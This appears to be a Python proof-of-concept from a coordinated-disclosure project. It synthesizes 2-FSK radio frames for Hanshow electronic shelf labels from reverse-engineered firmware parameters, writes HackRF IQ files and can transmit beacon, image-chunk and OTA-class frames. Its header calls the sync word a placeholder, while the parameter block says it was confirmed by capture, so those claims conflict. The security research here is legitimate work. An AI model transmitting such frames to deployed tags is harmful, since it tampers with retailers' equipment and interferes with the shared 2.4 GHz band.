#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
rf_hackrf_tx_poc.py  —  PoC EDUCATIVA de transmision RF con HackRF One
=====================================================================
ESL Hanshow (SoC TI CC2640R2F) · protocolo propietario 2-FSK (GenFSK).

QUE HACE
--------
Construye, *a partir de los parametros reverseados del firmware*, la trama que la
etiqueta espera por radio y la sintetiza a banda base IQ lista para HackRF:

    capa de aplicacion  (beacon 6B en claro / sesion 26B, CRC16 + AES-ECB)
        -> capa fisica  (preambulo + sync word + whitening PN9 + CRC HW radio)
            -> modulacion 2-FSK  -> IQ int8 (.c8)  -> hackrf_transfer

Sirve para ENTENDER y REPRODUCIR EN LABORATORIO el enlace sobre tu PROPIA
etiqueta, como parte de una divulgacion coordinada. No es una herramienta de
ataque a parque desplegado.

======================================================================
ALCANCE Y LIMITES  (leelo)
======================================================================
* USO: solo contra una etiqueta TUYA, en un entorno de laboratorio controlado,
  en el marco de la investigacion/divulgacion coordinada de este proyecto.
* CLAVE: el dump esta SIN APROVISIONAR; la clave de transporte real vale 0xFF..FF.
  Este PoC usa por defecto esa clave por-defecto / imaginaria. Por tanto solo
  "habla" con una etiqueta que tenga esa misma clave (una unidad de laboratorio
  sin aprovisionar). NO funciona contra unidades de campo aprovisionadas: su
  clave real no esta aqui y este PoC no la maneja ni la pide.
* TRANSMISION: por defecto NO transmite. Escribe el fichero IQ e imprime el
  comando hackrf_transfer. Solo emite si pasas --transmit, y aun asi avisa.
  Emitir en 2.4 GHz es TU responsabilidad legal y puede interferir con otros
  equipos (ISM). No emitas si no sabes el marco regulatorio de tu jurisdiccion.
* FIDELIDAD: los parametros de APLICACION (clases, tamanos, CRC16-XMODEM, modo
  AES-ECB, freq=2400+canal/2) estan CONFIRMADOS del firmware. Los parametros de
  CAPA FISICA del radio (longitud de preambulo, VALOR de la sync word, whitening
  on/off, CRC HW) el firmware los construye en RAM en ejecucion y NO son todos
  recuperables del dump estatico: aqui van los valores tipicos de GenFSK del
  CC26xx y una sync word PLACEHOLDER. Para que una etiqueta real haga ACK,
  CONFIRMA esos 4 parametros con una captura SDR/analizador del intercambio real
  y ajustalos abajo (seccion PHY_PARAMS). Mientras no lo hagas, la trama es
  didacticamente correcta pero puede no ser byte-perfecta en el aire.

Nada aqui incluye claves reales ni imagenes modificadas funcionales: eso se
reserva al canal privado con el fabricante (ver psirt-demo-guion.md).
======================================================================

Dependencias:  numpy, pycryptodome   (en .venv del proyecto)
Uso:  ./.venv/bin/python rf_hackrf_tx_poc.py --help
"""

import sys, os, argparse, struct
import numpy as np

# ---------------------------------------------------------------------------
# 1) PARAMETROS CONFIRMADOS DEL FIRMWARE  (reversing-log.md / firmware-architecture.md)
# ---------------------------------------------------------------------------
BEACON_LEN   = 6          # trama beacon, en claro (app_bcn_type_to_handler_idx, 0xB12A)
SESSION_LEN  = 26         # trama de sesion (app_cmd_type_to_handler_idx, 0xB7B8); 26B + CRC
CLASS_MASK   = 0xE0       # clase = pkt[0] & 0xE0
CLEARTEXT    = {0x60, 0x80, 0xE0}   # clases que NO se cifran; el resto van AES-128-ECB

# Clases de beacon (pkt[0]&0xE0) -> handler, del clasificador real:
BEACON_CLASSES = {
    0x20: "slot_cmd",         0x40: "wake+poll_diferido", 0x60: "poll_inmediato",
    0x80: "nop",              0xC0: "ota_wake_wait",      0xE0: "nop",
    0x00: "set_timing_cfg",   0xA0: "scan_wait",
}
# Clases de sesion (26B) relevantes:
SESSION_CLASSES = {
    0xA0: "mensaje 26B -> evt 0x400",
    0x40: "CHUNK DE IMAGEN EPD -> evt 0x40 (reparte por subtipo pkt[0]&0x1F, pkt[3]&0xF)",
    0x20: "bloque OTA (estado 20)",
}

# Frecuencia: freq_MHz = 2400 + canal/2   (rf_set_phy_mode_freq_txpower, CMD_FS)
def channel_to_hz(ch):   return int((2400 + ch/2.0) * 1_000_000)
DEFAULT_CHANNEL = 174    # -> 2487 MHz, el valor presente en el volcado

# PHY 2-FSK (CMD_PROP_RADIO_SETUP, parche rf_patch_cpe_genfsk):
FSK_DEVIATION_HZ = 186_000      # desviacion ~186 kHz  (CONFIRMADO)
FSK_BAUD_MODE0   = 100_000      # modo 0: 100 kbaud    (CONFIRMADO)
FSK_BAUD_MODE1   = 500_000      # modo 1: 500 kbaud    (CONFIRMADO)

# ---------------------------------------------------------------------------
# 2) PARAMETROS DE CAPA FISICA  --  CONFIRMADOS POR CAPTURA SDR REAL
#    Medidos de un heartbeat real (CTRL 0x81) capturado con HackRF el 2026-11-16:
#    freq 2401 MHz (canal 2), 2-GFSK 100 kbaud. Sync hallada con Hamming 0/32 y
#    frame descodificado coherente (canales 0xAE=174=canal de datos 2487 MHz).
# ---------------------------------------------------------------------------
PHY_PARAMS = {
    "preamble_byte":  0xAA,    # confirmado: preambulo 0xAA (AAAAAAAA en el aire)
    "preamble_len":   4,       # confirmado: 4 bytes
    "sync_word":      0x52567853,  # CONFIRMADO (= g_node_radio_ids[2:6]); 32b MSB-first
    "sync_bits":      32,      # confirmado: 32 bits
    "whitening":      False,   # CONFIRMADO: sin whitening (frame legible en claro)
    "hw_crc":         True,    # CRC del radio: 2 bytes al final, big-endian
    "hw_crc_init":    0x1D0F,  # CONFIRMADO: CRC-16/AUG-CCITT (poly 0x1021, init 0x1D0F) sobre payload
    "msb_first":      True,    # confirmado: MSB-first, polaridad normal (sin invert)
}

# ---------------------------------------------------------------------------
# 3) CRC-16/XMODEM  (== crc16_ccitt del firmware @0xCA4C, seed=0x0000, poly 0x1021 MSB)
# ---------------------------------------------------------------------------
def crc16_xmodem(data: bytes, seed: int = 0x0000) -> int:
    crc = seed
    for b in data:
        crc ^= b << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) if (crc & 0x8000) else (crc << 1)
            crc &= 0xFFFF
    return crc

# ---------------------------------------------------------------------------
# 4) CAPA DE APLICACION  (lo que el firmware parsea)
# ---------------------------------------------------------------------------
def aes_ecb_encrypt(block16: bytes, key16: bytes) -> bytes:
    from Crypto.Cipher import AES
    assert len(block16) == 16 and len(key16) == 16
    return AES.new(key16, AES.MODE_ECB).encrypt(block16)

def build_beacon(class_byte: int, payload: bytes = b"") -> bytes:
    """Beacon de 6B EN CLARO: [0]=clase | [1..4]=payload | [5]=byte de control (CRC8 bajo)."""
    body = bytes([class_byte]) + (payload + b"\x00"*4)[:4]
    crc = crc16_xmodem(body) & 0xFF            # el 6º byte: byte bajo del CRC (didactico)
    return body + bytes([crc])

def build_session(class_byte: int, payload: bytes, key16: bytes) -> bytes:
    """
    Sesion 26B. [0]=clase. Si la clase NO esta en CLEARTEXT, el cuerpo va AES-128-ECB
    (bloques de 16B, el modo real del firmware). Se añade CRC16 de aplicacion al final.
    """
    # cuerpo de 24B (26 - 1 clase - ... dejamos 2 para CRC): payload util = 23B
    raw = (payload + b"\x00"*23)[:23]
    frame = bytes([class_byte]) + raw                     # 24 bytes
    cls = class_byte & CLASS_MASK
    if cls not in CLEARTEXT:
        # cifra en bloques de 16B (ECB). El 1er byte (clase) va en claro en el aire;
        # aqui ciframos el cuerpo de 24B -> se rellena a 32B (2 bloques) de forma didactica.
        body = frame[1:]
        body = (body + b"\x00"*((16 - len(body) % 16) % 16))
        enc = b"".join(aes_ecb_encrypt(body[i:i+16], key16) for i in range(0, len(body), 16))
        frame = bytes([class_byte]) + enc[:23]            # recorta a 24B totales (didactico)
    crc = crc16_xmodem(frame)
    out = frame + struct.pack(">H", crc)                  # 26B
    return out[:SESSION_LEN]

# ---------------------------------------------------------------------------
# 5) CAPA FISICA  (lo que el radio del CC26xx pone en el aire; HackRF debe sintetizarlo)
# ---------------------------------------------------------------------------
def pn9_whiten(data: bytes, seed: int = 0x1FF) -> bytes:
    """Whitener PN9 estilo CC13xx/CC26xx (LFSR x^9+x^5+1), LSB-first sobre cada byte."""
    out = bytearray(); lfsr = seed & 0x1FF
    for b in data:
        wb = 0
        for i in range(8):
            wb |= (((b >> i) & 1) ^ (lfsr & 1)) << i
            nb = ((lfsr & 1) ^ ((lfsr >> 5) & 1)) & 1
            lfsr = (lfsr >> 1) | (nb << 8)
        out.append(wb & 0xFF)
    return bytes(out)

def bytes_to_bits(data: bytes, msb_first: bool = True) -> np.ndarray:
    bits = np.unpackbits(np.frombuffer(data, dtype=np.uint8))
    if not msb_first:
        bits = bits.reshape(-1, 8)[:, ::-1].reshape(-1)
    return bits.astype(np.int8)

def build_phy_frame(app_payload: bytes, p=PHY_PARAMS) -> np.ndarray:
    """Devuelve el bitstream completo en el aire: preambulo + sync + [whiten(payload)+crc]."""
    pre = bytes([p["preamble_byte"]]) * p["preamble_len"]
    sync = p["sync_word"].to_bytes(p["sync_bits"] // 8, "big")
    payload = app_payload
    if p["hw_crc"]:
        payload = payload + struct.pack(">H", crc16_xmodem(payload, p["hw_crc_init"]))
    if p["whitening"]:
        payload = pn9_whiten(payload)       # el preambulo/sync NO se whiten-ean
    frame = pre + sync + payload
    return bytes_to_bits(frame, p["msb_first"])

# ---------------------------------------------------------------------------
# 6) MODULADOR 2-FSK (CPFSK de fase continua) -> IQ complejo
# ---------------------------------------------------------------------------
def fsk_modulate(bits: np.ndarray, fs: int, baud: int, dev_hz: int) -> np.ndarray:
    sps = int(round(fs / baud))
    if sps < 2:
        raise SystemExit("samp-rate demasiado baja para este baud (sps<2)")
    symbols = np.repeat(np.where(bits > 0, 1.0, -1.0), sps)   # +1 -> +dev, 0 -> -dev
    # frecuencia instantanea -> fase acumulada (continua)
    inst_f = symbols * dev_hz
    phase = 2 * np.pi * np.cumsum(inst_f) / fs
    iq = np.exp(1j * phase).astype(np.complex64)
    # pequeña rampa de entrada/salida para no chasquear el espectro
    ramp = min(sps * 4, len(iq) // 4)
    if ramp > 0:
        w = np.linspace(0, 1, ramp)
        iq[:ramp]  *= w
        iq[-ramp:] *= w[::-1]
    return iq

def iq_to_hackrf_c8(iq: np.ndarray) -> bytes:
    """HackRF espera int8 I/Q intercalado (formato 'c8')."""
    scale = 100.0  # margen para no saturar (-127..127)
    i = np.clip(np.round(iq.real * scale), -127, 127).astype(np.int8)
    q = np.clip(np.round(iq.imag * scale), -127, 127).astype(np.int8)
    inter = np.empty(iq.size * 2, dtype=np.int8)
    inter[0::2] = i; inter[1::2] = q
    return inter.tobytes()

# ---------------------------------------------------------------------------
# 7) MAIN
# ---------------------------------------------------------------------------
def hexdump(b): return " ".join("%02X" % x for x in b)

def main():
    ap = argparse.ArgumentParser(
        description="PoC educativa: sintetiza trama 2-FSK de la ESL Hanshow para HackRF.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Recuerda: solo contra tu etiqueta de laboratorio. Emitir es tu responsabilidad.")
    ap.add_argument("--mode", choices=["beacon", "session"], default="beacon")
    ap.add_argument("--class", dest="cls", default="0x60",
                    help="clase pkt[0]&0xE0 (beacon: 0x60 poll-now; sesion: 0x40 chunk imagen)")
    ap.add_argument("--channel", type=int, default=DEFAULT_CHANNEL, help="canal (freq=2400+canal/2 MHz)")
    ap.add_argument("--baud", type=int, default=FSK_BAUD_MODE0, help="100000 (modo0) o 500000 (modo1)")
    ap.add_argument("--samp-rate", type=int, default=4_000_000, help="muestreo HackRF (>= 2 Msps)")
    ap.add_argument("--key", default="FF"*16, help="clave de transporte (32 hex). Por defecto 0xFF..FF (sin aprovisionar)")
    ap.add_argument("--payload", default="", help="payload util en hex (opcional)")
    ap.add_argument("--out", default="hanshow_frame.c8", help="fichero IQ de salida (int8 I/Q)")
    ap.add_argument("--transmit", action="store_true",
                    help="EMITIR con hackrf_transfer (requiere confirmacion). Por defecto NO emite.")
    ap.add_argument("--gain", type=int, default=20, help="ganancia TX HackRF (-x), 0..47")
    args = ap.parse_args()

    cls = int(args.cls, 16)
    key = bytes.fromhex(args.key)
    if len(key) != 16:
        raise SystemExit("--key debe ser 16 bytes (32 hex)")
    payload = bytes.fromhex(args.payload) if args.payload else b""
    freq = channel_to_hz(args.channel)

    print("=" * 70)
    print(" PoC EDUCATIVA RF -> HackRF  ·  ESL Hanshow CC2640R2F")
    print("=" * 70)
    print(" AVISO: laboratorio / tu propia etiqueta / divulgacion coordinada.")
    print("        Clave =", "0xFF..FF (SIN aprovisionar)" if key == b"\xff"*16 else "[provista]",
          "-> solo habla con una etiqueta de esa clave.")
    print("-" * 70)

    # --- capa de aplicacion ---
    if args.mode == "beacon":
        app = build_beacon(cls, payload)
        print(" Beacon %dB (clase 0x%02X = %s), EN CLARO:" % (len(app), cls,
              BEACON_CLASSES.get(cls & 0xE0, "?")))
    else:
        app = build_session(cls, payload, key)
        enc = (cls & 0xE0) not in CLEARTEXT
        print(" Sesion %dB (clase 0x%02X = %s), %s:" % (len(app), cls,
              SESSION_CLASSES.get(cls & 0xE0, "?"), "AES-128-ECB" if enc else "EN CLARO"))
    print("   APP :", hexdump(app))

    # --- capa fisica + modulacion ---
    bits = build_phy_frame(app)
    print(" PHY : preambulo %dx0x%02X + sync 0x%0*X + %s%s"
          % (PHY_PARAMS["preamble_len"], PHY_PARAMS["preamble_byte"],
             PHY_PARAMS["sync_bits"]//4, PHY_PARAMS["sync_word"],
             "PN9+" if PHY_PARAMS["whitening"] else "", "CRCradio" if PHY_PARAMS["hw_crc"] else "sinCRCradio"))
    print("       (preambulo/sync/whitening/CRC-radio: VERIFICAR con captura real, ver cabecera)")
    print("       bits en el aire:", len(bits))

    iq = fsk_modulate(bits, args.samp_rate, args.baud, FSK_DEVIATION_HZ)
    raw = iq_to_hackrf_c8(iq)
    with open(args.out, "wb") as f:
        f.write(raw)
    dur_ms = 1000.0 * len(iq) / args.samp_rate
    print("-" * 70)
    print(" 2-FSK: dev=%d Hz  baud=%d  fs=%d  sps=%d  dur=%.2f ms"
          % (FSK_DEVIATION_HZ, args.baud, args.samp_rate, args.samp_rate // args.baud, dur_ms))
    print(" IQ escrito en: %s  (%d bytes int8 I/Q)" % (os.path.abspath(args.out), len(raw)))
    cmd = ("hackrf_transfer -t %s -f %d -s %d -x %d -a 1"
           % (args.out, freq, args.samp_rate, args.gain))
    print(" Freq = %d Hz (canal %d)" % (freq, args.channel))
    print("-" * 70)
    print(" Para EMITIR (bajo tu responsabilidad):")
    print("   " + cmd)

    if args.transmit:
        print("-" * 70)
        print(" !! --transmit activo: vas a EMITIR en %.3f GHz." % (freq/1e9))
        resp = input(" Escribe 'EMITIR' para confirmar (lab/tu etiqueta): ").strip()
        if resp == "EMITIR":
            import subprocess
            subprocess.run(cmd.split(), check=False)
        else:
            print(" Cancelado. No se emitio.")

if __name__ == "__main__":
    main()
